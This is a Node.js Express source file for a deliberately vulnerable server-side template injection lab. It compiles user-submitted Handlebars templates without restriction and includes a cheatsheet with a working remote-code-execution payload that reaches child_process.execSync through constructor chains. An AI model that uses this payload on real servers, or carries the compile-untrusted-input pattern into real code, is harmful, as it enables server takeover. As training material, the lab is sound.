import express from 'express';
import Handlebars from 'handlebars';

const app = express();
app.use(express.urlencoded({ extended: false }));

const TITLE = 'SSTI Lab — Handlebars (Node.js)';
const CHEATSHEET = [
  'Probe:   {{greeting}}  -> Hello, world!',
  'RCE:     {{#with "s" as |str|}}',
  '           {{str.split("").constructor.constructor("return process")().mainModule',
  '             .require(\\"child_process\\").execSync(\\"id\\").toString()}}',
  '         {{/with}}',
  'Proto:   try accessing constructor chains',
  'Helper:  {{#each this}}{{@key}}={{this}}{{/each}}',
].join('\n');

function esc(s) {
  return (s ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;')
                  .replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

function page(payload, resultBlock) {
  return `<!DOCTYPE html>
<html><head><title>${TITLE}</title></head><body>
<h1>${TITLE}</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">${esc(payload)}</textarea><br><br>
  <input type="submit" value="Render">
</form>
${resultBlock}
<hr><h2>Cheatsheet</h2><pre>${esc(CHEATSHEET)}</pre>
</body></html>`;
}

app.get('/', (_req, res) => {
  res.send(page('{{greeting}}', ''));
});

app.post('/', (req, res) => {
  const payload = req.body.payload ?? '';
  let block;
  try {
    const tmpl = Handlebars.compile(payload);
    const result = tmpl({ greeting: 'Hello, world!' });
    block = `<h2>Result</h2><pre>${esc(result)}</pre>`;
  } catch (e) {
    block = `<h2>Error</h2><pre>${esc(e.message)}</pre>`;
  }
  res.send(page(payload, block));
});

app.listen(8080);
